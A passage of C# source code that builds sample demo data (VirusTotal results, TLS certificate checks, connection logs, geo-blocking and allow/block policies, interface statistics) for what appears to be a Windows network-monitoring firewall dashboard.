            rep.GraphEdges.Add(new ForensicGraphEdge { FromId = "prof_1", ToId = "w_news", Label = "VisitedPage" });
            rep.GraphEdges.Add(new ForensicGraphEdge { FromId = "prof_2", ToId = "w_sec", Label = "HTTPS TLS 1.3" });
            rep.GraphEdges.Add(new ForensicGraphEdge { FromId = "w_mail", ToId = "n_mail", Label = "UDP/443 QUIC" });
            rep.GraphEdges.Add(new ForensicGraphEdge { FromId = "w_news", ToId = "ad_rtb", Label = "AdIframeLoaded" });
            rep.GraphEdges.Add(new ForensicGraphEdge { FromId = "ad_rtb", ToId = "n_blk", Label = "Blocked Ad Callout", IsDashed = true, IsBlocked = true });
            rep.GraphEdges.Add(new ForensicGraphEdge { FromId = "w_sec", ToId = "n_sec", Label = "TCP/443 TLS" });
            return rep;
        }

        private static VirusTotalReport BuildSampleVirusTotalReport()
        {
            VirusTotalReport vt = new VirusTotalReport
            {
                Ok = true,
                FilePath = "C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe",
                FileName = "chrome.exe",
                FileSizeBytes = 3274816,
                Sha256 = "4e81d0a92b7f6c31850e4d29a7b13f880c62d4e19a35b708f12c94e63a8b50d2",
                Sha1 = "9c3a710f4b82e15d60a3c894b712e5f0d8a4192b",
                Md5 = "7a19c302e84b1f6d95a20c4e8b31d7f0",
                SignatureSummary = "Signed · Google LLC",
                FileVersion = "131.0.6778.109 (Google LLC)",
                MaliciousCount = 0,
                SuspiciousCount = 0,
                HarmlessCount = 66,
                UndetectedCount = 6,
                TotalEngines = 72,
                Reputation = 94,
                LastAnalysisLocal = DateTime.Now.ToString("yyyy-MM-dd 11:50:12"),
                GuiReportUrl = "https://www.virustotal.com/gui/file/4e81d0a92b7f6c31850e4d29a7b13f880c62d4e19a35b708f12c94e63a8b50d2",
                GuiUploadUrl = "https://www.virustotal.com/gui/home/upload"
            };
            vt.Engines.Add(new VirusTotalEngineRow { EngineName = "Microsoft", Category = "harmless", EngineVersion = "1.1.24090.11", EngineUpdate = "20261206", Result = "Clean / Undetected" });
            vt.Engines.Add(new VirusTotalEngineRow { EngineName = "CrowdStrike Falcon", Category = "harmless", EngineVersion = "1.0", EngineUpdate = "20261206", Result = "Clean (win/malicious_confidence_0%)" });
            vt.Engines.Add(new VirusTotalEngineRow { EngineName = "SentinelOne", Category = "harmless", EngineVersion = "24.2.1.1", EngineUpdate = "20261206", Result = "Clean / Undetected" });
            vt.Engines.Add(new VirusTotalEngineRow { EngineName = "Sophos", Category = "harmless", EngineVersion = "2.5.5.0", EngineUpdate = "20261206", Result = "Clean / Undetected" });
            vt.Engines.Add(new VirusTotalEngineRow { EngineName = "ESET-NOD32", Category = "harmless", EngineVersion = "30340", EngineUpdate = "20261206", Result = "Clean / Undetected" });
            vt.Engines.Add(new VirusTotalEngineRow { EngineName = "BitDefender", Category = "harmless", EngineVersion = "7.2", EngineUpdate = "20261206", Result = "Clean / Undetected" });
            vt.Engines.Add(new VirusTotalEngineRow { EngineName = "Malwarebytes", Category = "harmless", EngineVersion = "4.5.5.54", EngineUpdate = "20261206", Result = "Clean / Undetected" });
            vt.Engines.Add(new VirusTotalEngineRow { EngineName = "Google", Category = "harmless", EngineVersion = "1733480000", EngineUpdate = "20261206", Result = "Clean / Signed Google LLC" });
            return vt;
        }

        private static TlsCertInspectionReport BuildSampleCertReport()
        {
            return new TlsCertInspectionReport
            {
                RemoteIp = "140.82.114.4",
                RemotePort = 443,
                SniHostname = "github.com",
                DiscoveredDomain = "github.com",
                Badge = "OK · Sectigo",
                IsValid = true,
                IsHighRiskCa = false,
                EngineUsed = "OpenSSL CLI (C:\\Program Files\\Git\\usr\\bin\\openssl.exe)",
                VerifyStatusLine = "VERIFIED OK — Verify return code: 0 (ok)",
                Subject = "CN=github.com",
                SubjectAltNames = "github.com, www.github.com",
                Issuer = "C=GB, ST=Greater Manchester, L=Salford, O=Sectigo Limited, CN=Sectigo ECC Domain Validation Secure Server CA",
                IssuerOrg = "Sectigo",
                IssuerCountry = "GB",
                NotBefore = "Feb  5 00:00:00 2026 GMT",
                NotAfter = "Feb  5 23:59:59 2027 GMT",
                Sha256Fingerprint = "7B:9C:3E:A4:19:50:D2:8F:0E:44:B1:83:6A:22:C9:05:71:E8:3D:A0:4B:11:9F:6C:58:2A:D4:70:1E:B3:92:08",
                RawOutput = "subject=CN = github.com\r\nissuer=C = GB, O = Sectigo Limited, CN = Sectigo ECC Domain Validation Secure Server CA\r\nnotBefore=Feb  5 00:00:00 2026 GMT\r\nnotAfter=Feb  5 23:59:59 2027 GMT\r\nX509v3 Subject Alternative Name:\r\n    DNS:github.com, DNS:www.github.com\r\n\r\n--- OpenSSL Handshake ---\r\nCONNECTED(00000194)\r\nPeer signing digest: SHA256\r\nServer Temp Key: X25519, 253 bits\r\nSSL handshake has read 3198 bytes and written 412 bytes\r\nVerification: OK\r\nVerified peername: github.com\r\nVerify return code: 0 (ok)",
                CheckedUtc = DateTime.UtcNow
            };
        }

        private static List<ConnectionRecord> BuildNeutralSearchRows(TelemetrySnapshot showcase)
        {
            List<ConnectionRecord> list = new List<ConnectionRecord>(showcase.ActiveConnections);
            string today = DateTime.Now.ToString("yyyy-MM-dd");
            list.Insert(0, new ConnectionRecord
            {
                TimestampUtcIso = DateTime.Parse(today + " 17:38:03").ToUniversalTime().ToString("o"),
                DateTimeLocal = today + " 17:38:03",
                TimestampLocal = "17:38:03",
                Direction = "OUT",
                Protocol = "TCP",
                ServiceLabel = "HTTPS (443)",
                SourceEndpoint = "192.0.2.25:54316",
                DestinationEndpoint = "223.5.5.5:443",
                RemoteIp = "223.5.5.5",
                RemotePort = 443,
                Domain = "dns.alidns.com.cn",
                DomainDisplay = "dns.alidns.com.cn",
                CanViewCert = false,
                CertStatus = "N/A",
                CountryCode = "CN",
                RegionBadge = "CN/HK/MO",
                ProcessId = 9412,
                ProcessDisplay = "updater-helper.exe",
                InterfaceName = "Ethernet",
                FirewallProfile = "Private",
                InterfaceTooltip = "Interface: Ethernet (1 Gbps)  |  Firewall Profile: Private (ON)",
                Reason = "WFP GeoIP Block (CN) + .cn TLD",
                Verdict = "BLOCKED",
                ShowBlockButton = false,
                ShowAllowButton = true
            });
            return list;
        }

        private static TelemetrySnapshot BuildNeutralVerificationSnapshot(MainWidgetWindow win)
        {
            SecurityPolicyConfig pol = new SecurityPolicyConfig();
            pol.CustomRegions.Add(new CustomRegionPolicy
            {
                Id = "cr01de99",
                Kind = "Country",
                Code = "VE",
                Name = "Block Venezuela (VE)",
                Enabled = true
            });
            pol.CustomRegions.Add(new CustomRegionPolicy
            {
                Id = "cr02tld1",
                Kind = "Tld",
                Code = ".xyz",
                Name = "Block .xyz Domain/TLD",
                Enabled = true
            });
            pol.Blocklist.Add(new AllowlistEntry
            {
                Id = "d91c440e",
                Kind = "Cidr",
                Value = "203.0.113.0/24",
                Note = "Quick Block (Cidr)",
                ExpiresUtcIso = null
            });
            pol.Blocklist.Add(new AllowlistEntry
            {
                Id = "e72a119b",
                Kind = "Domain",
                Value = "ad-sync.example.org",
                Note = "Quick Block (Domain)",
                ExpiresUtcIso = null
            });
            pol.Allowlist.Add(new AllowlistEntry
            {
                Id = "a104f92c",
                Kind = "Domain",
                Value = "api.anthropic.com",
                Note = "Verified LLM API Endpoint",
                ExpiresUtcIso = null
            });
            pol.Allowlist.Add(new AllowlistEntry
            {
                Id = "b83e120a",
                Kind = "Process",
                Value = "C:\\Windows\\System32\\svchost.exe",
                Note = "Windows Update Temporary Check",
                ExpiresUtcIso = DateTime.UtcNow.AddMinutes(14).ToString("o")
            });
            pol.IgnoredRules.Add(new IgnoreRuleEntry
            {
                Id = "ig01edge",
                Scope = "Process+Target",
                ProcessName = "msedge.exe",
                TargetValue = "browser-telemetry.example.com",
                CreatedLocal = DateTime.Now.ToString("yyyy-MM-dd 16:40:12"),
                SuppressedCount = 24,
                Note = "Muted process+target UI noise (WFP + audit log active)"
            });
            pol.IgnoredRules.Add(new IgnoreRuleEntry
            {
                Id = "ig02sys0",
                Scope = "Domain",
                ProcessName = "*",
                TargetValue = "cdn-ping.example.net",
                CreatedLocal = DateTime.Now.ToString("yyyy-MM-dd 17:12:05"),
                SuppressedCount = 11,
                Note = "Kernel/System socket fallback -> Domain mute"
            });

            TelemetrySnapshot s = new TelemetrySnapshot
            {
                EngineMode = "ENFORCING",
                WfpKernelActive = true,
                WfpStatusDetail = "Enforcing (4,812 IPv4 + 3,190 IPv6 supernet spans · Dynamic WFP Fail-Safe)",
                FirewallProfiles = "All Profiles ON",
                ActiveInterfaceName = "Ethernet",
                ActiveConnectionType = "Ethernet",
                ActiveInterfaceMac = "00:53:00:1A:2B:3C",
                ActiveInterfaceDescription = "Intel(R) Ethernet Controller I225-V",
                ActiveInterfaceLinkSpeed = "1 Gbps",
                ActiveInterfaceIp = "192.0.2.25",
                ActiveInterfaceRxBytes = 4187593114L,
                ActiveInterfaceTxBytes = 988421386L,
                ActiveInterfaceTotalBytes = 5176014500L,
                ActiveInterfaceTotalText = "4.82 GB",
                SocketEstatsActive = true,
                ActiveFirewallProfile = "Private",
                ActiveProfileFirewallOn = true,
                DataRateRxText = "↓ 2.48 MB/s",
                DataRateTxText = "↑ 312 KB/s",
                DataSpeedSummary = "↓ 2.48 MB/s   ↑ 312 KB/s",
                VpnTunnelDetected = false,
                VpnAdapterName = "",
                PublicIp = "198.51.100.42",
                PublicCountryCode = "US",
                PublicCountryName = "United States",
                PublicProviderOrg = "Tier-1 Carrier",
                PublicIpTrustBadge = "VERIFIED (3/3 Quorum)",
                PublicIpTrustDetail = "Consensus sources: Amazon AWS, Ipify Global, Cloudflare Anycast | Offline WSPGEO01 Canary Gate PASS",
                GeoIpBuiltUtc = DateTime.UtcNow.ToString("yyyy-MM-dd"),
                GeoIpCountriesCount = 239,
                WfpIpv4RangesInstalled = 4812,
                WfpIpv6RangesInstalled = 3190,
                WfpDynamicDomainIpsBlocked = 3,
                TlsEngineSummary = "OpenSSL CLI (C:\\Program Files\\Git\\usr\\bin\\openssl.exe)",
                TlsVerifiedDomainsCount = 5,
                MonitorRemainingSeconds = 0,
                ActiveAllowedConnections = 7,
                TotalTrackedSession = 148,
                TotalFlaggedNonFvey = 1,
                TotalBlockedOutbound = 9,
                TotalBlockedInbound = 42,
                BlockedChina = 19,
                BlockedRussia = 14,
                BlockedIran = 5,
                BlockedMiddleEast = 4,
                BlockedAsiaPacific = 9,
                BlockedDomains = 3,
                AllowedSparkline = new int[] { 4, 5, 5, 6, 7, 5, 6, 8, 7, 6, 5, 6, 9, 8, 7, 6, 7, 8, 6, 5, 7, 6, 8, 7, 6, 6, 7, 6, 6, 6 },
                BlockedSparkline = new int[] { 0, 1, 0, 2, 1, 0, 0, 3, 1, 0, 1, 2, 0, 1, 4, 2, 0, 1, 0, 2, 1, 0, 3, 1, 0, 1, 2, 1, 0, 2 },
                Policy = pol
            };

            string today = DateTime.Now.ToString("yyyy-MM-dd");
            s.ActiveConnections = new List<ConnectionRecord>
            {
                new ConnectionRecord { DateTimeLocal = today + " 17:38:04", TimestampLocal = "17:38:04", Direction = "OUT", Protocol = "TCP", ServiceLabel = "HTTPS (443)", SourceEndpoint = "192.0.2.25:54318", DestinationEndpoint = "185.199.108.133:443", RemoteIp = "185.199.108.133", RemotePort = 443, Domain = "cdn-mirror.eu.example.de", DomainDisplay = "cdn-mirror.eu.example.de", CanViewCert = true, CertStatus = "OK", TlsCertBadge = "OK · DigiCert", TlsCertDetail = "OK · DigiCert — VERIFIED OK — Verify return code: 0 (ok)", CountryCode = "DE", CountryName = "Germany", RegionBadge = "ROW", ProviderOrg = "European Edge Mirror", Reason = "Non-FVEY Medium Threat (DE)", ProcessId = 5310, ProcessDisplay = "curl.exe", SignatureBadge = "Signed", State = "ESTABLISHED", InterfaceName = "Ethernet", FirewallProfile = "Private", InterfaceTooltip = "Interface: Ethernet (1 Gbps)  |  Firewall Profile: Private (ON)", Verdict = "LOGGED", ShowBlockButton = true, ShowAllowButton = false },
                new ConnectionRecord { DateTimeLocal = today + " 17:38:03", TimestampLocal = "17:38:03", Direction = "OUT", Protocol = "TCP", ServiceLabel = "HTTPS (443)", SourceEndpoint = "192.0.2.25:54316", DestinationEndpoint = "160.79.104.10:443", RemoteIp = "160.79.104.10", RemotePort = 443, Domain = "api.anthropic.com", DomainDisplay = "api.anthropic.com", CanViewCert = true, CertStatus = "OK", TlsCertBadge = "OK · Google", TlsCertDetail = "OK · Google — VERIFIED OK — Verify return code: 0 (ok)", CountryCode = "US", CountryName = "United States", RegionBadge = "FVEY", ProviderOrg = "Anthropic PBC", Reason = "FVEY Ally (Trusted)", ProcessId = 4812, ProcessDisplay = "https-client.exe", SignatureBadge = "Signed", State = "ESTABLISHED", InterfaceName = "Ethernet", FirewallProfile = "Private", InterfaceTooltip = "Interface: Ethernet (1 Gbps)  |  Firewall Profile: Private (ON)", Verdict = "ALLOWED", ShowBlockButton = true, ShowAllowButton = false },
                new ConnectionRecord { DateTimeLocal = today + " 17:38:02", TimestampLocal = "17:38:02", Direction = "OUT", Protocol = "TCP", ServiceLabel = "HTTPS (443)", SourceEndpoint = "192.0.2.25:54310", DestinationEndpoint = "140.82.114.4:443", RemoteIp = "140.82.114.4", RemotePort = 443, Domain = "github.com", DomainDisplay = "github.com", CanViewCert = true, CertStatus = "OK", TlsCertBadge = "OK · Sectigo", TlsCertDetail = "OK · Sectigo — VERIFIED OK — Verify return code: 0 (ok)", CountryCode = "US", CountryName = "United States", RegionBadge = "FVEY", ProviderOrg = "GitHub Inc", Reason = "FVEY Ally (Tracked)", ProcessId = 7120, ProcessDisplay = "git-remote-https.exe", SignatureBadge = "Signed", State = "ESTABLISHED", InterfaceName = "Ethernet", FirewallProfile = "Private", InterfaceTooltip = "Interface: Ethernet (1 Gbps)  |  Firewall Profile: Private (ON)", Verdict = "ALLOWED", ShowBlockButton = true, ShowAllowButton = false },
                new ConnectionRecord { DateTimeLocal = today + " 17:37:58", TimestampLocal = "17:37:58", Direction = "OUT", Protocol = "TCP", ServiceLabel = "HTTPS (443)", SourceEndpoint = "192.0.2.25:54294", DestinationEndpoint = "20.190.159.2:443", RemoteIp = "20.190.159.2", RemotePort = 443, Domain = "login.microsoftonline.com", DomainDisplay = "login.microsoftonline.com", CanViewCert = true, CertStatus = "OK", TlsCertBadge = "OK · Microsoft", TlsCertDetail = "OK · Microsoft — VERIFIED OK — Verify return code: 0 (ok)", CountryCode = "US", CountryName = "United States", RegionBadge = "FVEY", ProviderOrg = "Microsoft Entra ID", Reason = "FVEY Ally (Tracked)", ProcessId = 1940, ProcessDisplay = "svchost.exe [TokenBroker]", SignatureBadge = "OS-Signed", State = "ESTABLISHED", InterfaceName = "Ethernet", FirewallProfile = "Domain", InterfaceTooltip = "Interface: Ethernet (1 Gbps)  |  Firewall Profile: Domain (ON)", Verdict = "ALLOWED", ShowBlockButton = true, ShowAllowButton = false },
                new ConnectionRecord { DateTimeLocal = today + " 17:37:51", TimestampLocal = "17:37:51", Direction = "OUT", Protocol = "TCP", ServiceLabel = "HTTPS (443)", SourceEndpoint = "192.0.2.25:54280", DestinationEndpoint = "104.18.32.47:443", RemoteIp = "104.18.32.47", RemotePort = 443, Domain = "cloudflare.com", DomainDisplay = "cloudflare.com", CanViewCert = true, CertStatus = "OK", TlsCertBadge = "OK · Google", TlsCertDetail = "OK · Google — VERIFIED OK — Verify return code: 0 (ok)", CountryCode = "CA", CountryName = "Canada (FVEY)", RegionBadge = "FVEY", ProviderOrg = "Cloudflare CDN", Reason = "FVEY Ally (Tracked)", ProcessId = 6388, ProcessDisplay = "msedge.exe", SignatureBadge = "Signed", State = "ESTABLISHED", InterfaceName = "Ethernet", FirewallProfile = "Private", InterfaceTooltip = "Interface: Ethernet (1 Gbps)  |  Firewall Profile: Private (ON)", Verdict = "ALLOWED", ShowBlockButton = true, ShowAllowButton = false },
                new ConnectionRecord { DateTimeLocal = today + " 17:37:44", TimestampLocal = "17:37:44", Direction = "OUT", Protocol = "TCP", ServiceLabel = "HTTPS-ALT (8443)", SourceEndpoint = "192.0.2.25:54261", DestinationEndpoint = "198.51.100.84:8443", RemoteIp = "198.51.100.84", RemotePort = 8443, Domain = "expired-staging.example.net", DomainDisplay = "expired-staging.example.net", CanViewCert = true, CertStatus = "BAD", TlsCertBadge = "FAIL · Expired", TlsCertDetail = "FAIL · Expired — Verify return code: 10 (certificate has expired)", CountryCode = "GB", CountryName = "United Kingdom (FVEY)", RegionBadge = "FVEY", ProviderOrg = "Lab Staging Edge", Reason = "FVEY Ally (Tracked)", ProcessId = 5104, ProcessDisplay = "curl.exe", SignatureBadge = "Signed", State = "ESTABLISHED", InterfaceName = "Ethernet", FirewallProfile = "Private", InterfaceTooltip = "Interface: Ethernet (1 Gbps)  |  Firewall Profile: Private (ON)", Verdict = "ALLOWED", ShowBlockButton = true, ShowAllowButton = false },
                new ConnectionRecord { DateTimeLocal = today + " 17:37:30", TimestampLocal = "17:37:30", Direction = "OUT", Protocol = "TCP", ServiceLabel = "HTTPS (443)", SourceEndpoint = "192.0.2.25:51802", DestinationEndpoint = "1.1.1.1:443", RemoteIp = "1.1.1.1", RemotePort = 443, Domain = "cloudflare-dns.com", DomainDisplay = "cloudflare-dns.com", CanViewCert = true, CertStatus = "OK", TlsCertBadge = "OK · DigiCert", TlsCertDetail = "OK · DigiCert — VERIFIED OK — Verify return code: 0 (ok)", CountryCode = "AU", CountryName = "Australia (FVEY)", RegionBadge = "FVEY", ProviderOrg = "APNIC / Cloudflare", Reason = "FVEY Ally (Tracked)", ProcessId = 1420, ProcessDisplay = "svchost.exe [Dnscache]", SignatureBadge = "OS-Signed", State = "ESTABLISHED", InterfaceName = "Ethernet", FirewallProfile = "Private", InterfaceTooltip = "Interface: Ethernet (1 Gbps)  |  Firewall Profile: Private (ON)", Verdict = "ALLOWED", ShowBlockButton = true, ShowAllowButton = false }
            };

            s.RecentBlockedEvents = new List<FirewallEventRecord>
            {
                new FirewallEventRecord { Sequence = 51, TimestampLocal = "17:38:03", Direction = "OUT", Protocol = "TCP", SourceEndpoint = "192.0.2.25:54316", DestinationEndpoint = "223.5.5.5:443", RemoteIp = "223.5.5.5", RemotePort = 443, Domain = "dns.alidns.com.cn", CertStatus = "N/A", TlsCertBadge = "Blocked (Skipped)", CountryCode = "CN", CountryName = "China", RegionBadge = "CN/HK/MO", ProcessId = 9412, ProcessDisplay = "updater-helper.exe", SignatureBadge = "Unsigned", InterfaceName = "Ethernet", FirewallProfile = "Private", Action = "BLOCKED", Reason = "WFP GeoIP Block (CN) + .cn TLD", IsOutboundBlock = true, ShowBlockButton = false, ShowAllowButton = true },
                new FirewallEventRecord { Sequence = 50, TimestampLocal = "17:37:55", Direction = "OUT", Protocol = "TCP", SourceEndpoint = "192.0.2.25:54299", DestinationEndpoint = "77.88.55.242:443", RemoteIp = "77.88.55.242", RemotePort = 443, Domain = "mc.yandex.ru", CertStatus = "N/A", TlsCertBadge = "Blocked (Skipped)", CountryCode = "RU", CountryName = "Russia", RegionBadge = "RU/BY", ProcessId = 6388, ProcessDisplay = "msedge.exe", SignatureBadge = "Signed", InterfaceName = "Ethernet", FirewallProfile = "Private", Action = "BLOCKED", Reason = "Blocked TLD (.ru) + GeoIP (RU)", IsOutboundBlock = true, ShowBlockButton = false, ShowAllowButton = true },
                new FirewallEventRecord { Sequence = 49, TimestampLocal = "17:37:47", Direction = "IN", Protocol = "TCP", SourceEndpoint = "5.160.247.18:49812", DestinationEndpoint = "192.0.2.25:445", RemoteIp = "5.160.247.18", RemotePort = 445, Domain = "—", CertStatus = "N/A", TlsCertBadge = "Blocked (Skipped)", CountryCode = "IR", CountryName = "Iran", RegionBadge = "IR", ProcessId = 4, ProcessDisplay = "NT Kernel & System", SignatureBadge = "System", InterfaceName = "Ethernet", FirewallProfile = "Public", Action = "BLOCKED", Reason = "WFP GeoIP Block (IR)", IsOutboundBlock = false, ShowBlockButton = false, ShowAllowButton = true },
                new FirewallEventRecord { Sequence = 48, TimestampLocal = "17:37:39", Direction = "OUT", Protocol = "TCP", SourceEndpoint = "192.0.2.25:54270", DestinationEndpoint = "203.0.113.19:8443", RemoteIp = "203.0.113.19", RemotePort = 8443, Domain = "ad-sync.example.org", CertStatus = "N/A", TlsCertBadge = "Blocked (Skipped)", CountryCode = "US", CountryName = "United States", RegionBadge = "FVEY", ProcessId = 8824, ProcessDisplay = "device-sync.exe", SignatureBadge = "Unsigned", InterfaceName = "Ethernet", FirewallProfile = "Private", Action = "BLOCKED", Reason = "Quick Block CIDR (203.0.113.0/24)", IsOutboundBlock = true, ShowBlockButton = false, ShowAllowButton = true },
                new FirewallEventRecord { Sequence = 47, TimestampLocal = "17:37:22", Direction = "IN", Protocol = "TCP", SourceEndpoint = "175.45.176.14:60211", DestinationEndpoint = "192.0.2.25:22", RemoteIp = "175.45.176.14", RemotePort = 22, Domain = "—", CertStatus = "N/A", TlsCertBadge = "Blocked (Skipped)", CountryCode = "KP", CountryName = "North Korea", RegionBadge = "APAC", ProcessId = 4, ProcessDisplay = "NT Kernel & System", SignatureBadge = "System", InterfaceName = "Ethernet", FirewallProfile = "Public", Action = "BLOCKED", Reason = "WFP GeoIP Block (KP · APAC)", IsOutboundBlock = false, ShowBlockButton = false, ShowAllowButton = true }
            };

            for (int ci = 0; ci < s.ActiveConnections.Count; ci++)
            {
                ConnectionRecord cr = s.ActiveConnections[ci];
                DateTime parsedLoc;
                if (DateTime.TryParse(cr.DateTimeLocal, out parsedLoc))
                {
                    if (parsedLoc > DateTime.Now) parsedLoc = parsedLoc.AddDays(-1);
                    cr.TimestampUtcIso = parsedLoc.ToUniversalTime().ToString("o");
                }
            }
            for (int bi = 0; bi < s.RecentBlockedEvents.Count; bi++)
            {
                FirewallEventRecord br = s.RecentBlockedEvents[bi];
                DateTime parsedBlk;
                if (DateTime.TryParse(today + " " + br.TimestampLocal, out parsedBlk))
                {
                    if (parsedBlk > DateTime.Now) parsedBlk = parsedBlk.AddDays(-1);
                    br.TimestampUtcIso = parsedBlk.ToUniversalTime().ToString("o");
                }
            }

            s.ActiveLanPeers = new List<LanPeerRecord>
            {
                new LanPeerRecord { PeerIp = "192.0.2.15", MacAddress = "00:53:00:1A:42:10", ScopeBadge = "LAN", InterfaceName = "Ethernet", FirewallProfile = "Private", NeighborState = "ACTIVE SESSION", ActiveServices = "RDP (3389), UDP/3389", Direction = "IN", ProcessSummary = "svchost.exe [TermService]" },
                new LanPeerRecord { PeerIp = "192.0.2.1", MacAddress = "00:53:00:00:01:FE", ScopeBadge = "LAN", InterfaceName = "Ethernet", FirewallProfile = "Private", NeighborState = "GATEWAY", ActiveServices = "Default Gateway", Direction = "—", ProcessSummary = "—" },
                new LanPeerRecord { PeerIp = "198.51.100.12", MacAddress = "00:53:00:7C:88:04", ScopeBadge = "CONTAINER / VM", InterfaceName = "vEthernet (WSL)", FirewallProfile = "Private", NeighborState = "PERMANENT", ActiveServices = "ARP Neighbor", Direction = "—", ProcessSummary = "—" }
            };
            s.NetworkInterfaces = new List<NetworkInterfaceDetailInfo>
            {
                new NetworkInterfaceDetailInfo
                {
                    Name = "Ethernet",
                    Description = "Intel(R) Ethernet Controller I225-V",
                    ConnectionType = "Ethernet",
                    IsUp = true,
                    IsCurrentTrafficPrimary = true,
                    StatusBadge = "ACTIVE TRAFFIC",
                    MacAddress = "00:53:00:1A:2B:3C",
                    IpAddress = "192.0.2.25",
                    DefaultGateway = "192.0.2.1",
                    LinkSpeed = "1 Gbps",
                    FirewallProfile = "Private",
                    FirewallEnabled = true,
                    LiveThroughputText = "↓ 2.48 MB/s  ↑ 312 KB/s",
                    RxBytes = 4187593114L,
                    TxBytes = 988421386L,
                    TotalBytes = 5176014500L,
                    TotalBytesText = "4.82 GB"
                },
                new NetworkInterfaceDetailInfo
                {
                    Name = "Wi-Fi",
                    Description = "Intel(R) Wi-Fi 6E AX210 160MHz",
                    ConnectionType = "Wi-Fi",
                    IsUp = true,
                    IsCurrentTrafficPrimary = false,
                    StatusBadge = "CONNECTED",
                    MacAddress = "00:53:00:4F:81:9A",
                    IpAddress = "192.0.2.88",
                    DefaultGateway = "192.0.2.1",
                    LinkSpeed = "866 Mbps",
                    FirewallProfile = "Private",
                    FirewallEnabled = true,
                    LiveThroughputText = "↓ 48.2 KB/s  ↑ 6.4 KB/s",
                    RxBytes = 589299712L,
                    TxBytes = 52848230L,
                    TotalBytes = 642147942L,
                    TotalBytesText = "612.40 MB"
                },
                new NetworkInterfaceDetailInfo
                {
                    Name = "vEthernet (WSL)",
                    Description = "Hyper-V Virtual Ethernet Adapter",
                    ConnectionType = "Container / VM",
                    IsUp = true,
                    IsCurrentTrafficPrimary = false,
                    StatusBadge = "CONNECTED",
                    MacAddress = "00:53:00:7C:88:01",
                    IpAddress = "198.51.100.1",
                    DefaultGateway = "",
                    LinkSpeed = "10 Gbps",
                    FirewallProfile = "Private",
                    FirewallEnabled = true,
                    LiveThroughputText = "↓ 0 B/s  ↑ 0 B/s",
                    RxBytes = 68157440L,
                    TxBytes = 30513562L,
                    TotalBytes = 98671002L,
                    TotalBytesText = "94.10 MB"
                }
            };
            s.IgnoredActiveConnectionsCount = 1;
            s.IgnoredBlockedEventsCount = 2;

            s.PqcStatus = new PqcVaultStatusInfo
            {
                PqcTier = "CNSA-2.0-FULL-DUAL",
                Cnsa20Compliant = true,
                VaultVerified = true,
                KemAlgorithm = "ML-KEM-1024 + DPAPI-HKDF-SHA512",
                PrimarySignatureAlgorithm = "ML-DSA-87",
                SecondarySignatureAlgorithm = "SLH-DSA-SHA2-256f",
                SymmetricCipher = "AES-256-CBC + HMAC-SHA512",
                OpenSslVersion = "OpenSSL 3.5+ (FIPS 203/204/205)",
                DekFingerprintShort = "a7f391c08e4b2d61",
                LatestChainHashShort = "e914bc702a58f31d…",
                CheckpointsCount = 18,
                SealedArtifactsCount = 3,
                SelfHealRecoveriesCount = 0,
                LastCheckpointLocal = today + " 17:36:12",
                StatusLine = "CNSA-2.0-FULL-DUAL · FIPS 203/204/205 Active (Key a7f391c08e…)"
            };
            s.AboutMeta = new AboutSystemMetaInfo
            {
                LogsSizeFormatted = "5.84 MiB",
                LogsDetailText = "7 streams · 8 .gz archives",
                InstallDateShort = "Oct 19, 2026",
                InstallDateDetail = "2026-10-19 09:15 Local",
                LastUpdateShort = DateTime.Now.ToString("MMM dd, yyyy", System.Globalization.CultureInfo.InvariantCulture),
                LastUpdateDetail = "v" + AppConstants.Version + " · " + today + " 17:35",
                HostOsDisplay = "Windows 11 Enterprise (x64)",
                HostBuildDetail = "Build 26100 · WFP Active (8,002 spans)"
            };

            return s;
        }

        private static ForensicTransferQueryReport BuildSampleForensicTransferReport()
        {
            DateTime baseUtc = DateTime.UtcNow;
            List<ForensicTransferRecord> rows = new List<ForensicTransferRecord>
            {
                new ForensicTransferRecord
                {
                    SessionId = "FT-01",
                    FirstSeenUtcIso = baseUtc.AddMinutes(-18).ToString("o"),
                    LastSeenUtcIso = baseUtc.AddSeconds(-4).ToString("o"),
                    IsActiveNow = true,
                    ConnectionType = "Ethernet",
                    InterfaceName = "Ethernet",
                    InterfaceMac = "00:53:00:1A:2B:3C",
                    InterfaceLinkSpeed = "1 Gbps",
                    LocalIp = "192.0.2.25",
                    LocalPort = 54310,
                    RemoteIp = "140.82.114.4",
                    RemotePort = 443,
                    Protocol = "TCP",
                    Direction = "OUT",
                    MacAddress = "GW 00:53:00:00:01:FE",
                    SiteOrDomain = "github.com",
                    PortAndService = "TCP/443 (HTTPS)",
                    ProcessId = 7120,
                    ProcessName = "git-remote-https.exe",
                    ActorCategory = "Process",
                    ActorDisplay = "git-remote-https.exe (7120) [CLI]",
                    CountryCode = "US",
                    Verdict = "ALLOWED",
                    ByteTelemetryMeasured = true,
                    TelemetryNote = "Kernel TCP EStats",
                    BytesReceived = 184549376L,
                    BytesSent = 14942208L,
                    TotalBytes = 199491584L,
                    AvgBytesPerSec = 185401.0,
                    PeakBytesPerSec = 6488064.0,
                    LastBytesPerSec = 248120.0
                },
                new ForensicTransferRecord
                {
                    SessionId = "FT-02",
                    FirstSeenUtcIso = baseUtc.AddMinutes(-42).ToString("o"),
                    LastSeenUtcIso = baseUtc.AddSeconds(-2).ToString("o"),
                    IsActiveNow = true,
                    ConnectionType = "Wi-Fi",
                    InterfaceName = "Wi-Fi",
                    InterfaceMac = "00:53:00:4F:81:9A",
                    InterfaceLinkSpeed = "866 Mbps",
                    LocalIp = "192.0.2.88",
                    LocalPort = 54280,
                    RemoteIp = "104.18.32.47",
                    RemotePort = 443,
                    Protocol = "TCP",
                    Direction = "OUT",
                    MacAddress = "GW 00:53:00:00:01:FE",
                    SiteOrDomain = "cloudflare.com",
                    PortAndService = "TCP/443 (HTTPS)",
                    ProcessId = 6388,
                    ProcessName = "msedge.exe",
                    ActorCategory = "Browser",
                    ActorDisplay = "msedge.exe (6388) [Browser]",
                    CountryCode = "CA",
                    Verdict = "ALLOWED",
                    ByteTelemetryMeasured = true,
                    TelemetryNote = "Kernel TCP EStats",
                    BytesReceived = 94371840L,
                    BytesSent = 4194304L,
                    TotalBytes = 98566144L,
                    AvgBytesPerSec = 39144.0,
                    PeakBytesPerSec = 3145728.0,
                    LastBytesPerSec = 84200.0
                },
                new ForensicTransferRecord
                {
                    SessionId = "FT-03",
                    FirstSeenUtcIso = baseUtc.AddMinutes(-14).ToString("o"),
                    LastSeenUtcIso = baseUtc.AddSeconds(-6).ToString("o"),
                    IsActiveNow = true,
                    ConnectionType = "Ethernet",
                    InterfaceName = "Ethernet",
                    InterfaceMac = "00:53:00:1A:2B:3C",
                    InterfaceLinkSpeed = "1 Gbps",
                    LocalIp = "192.0.2.25",
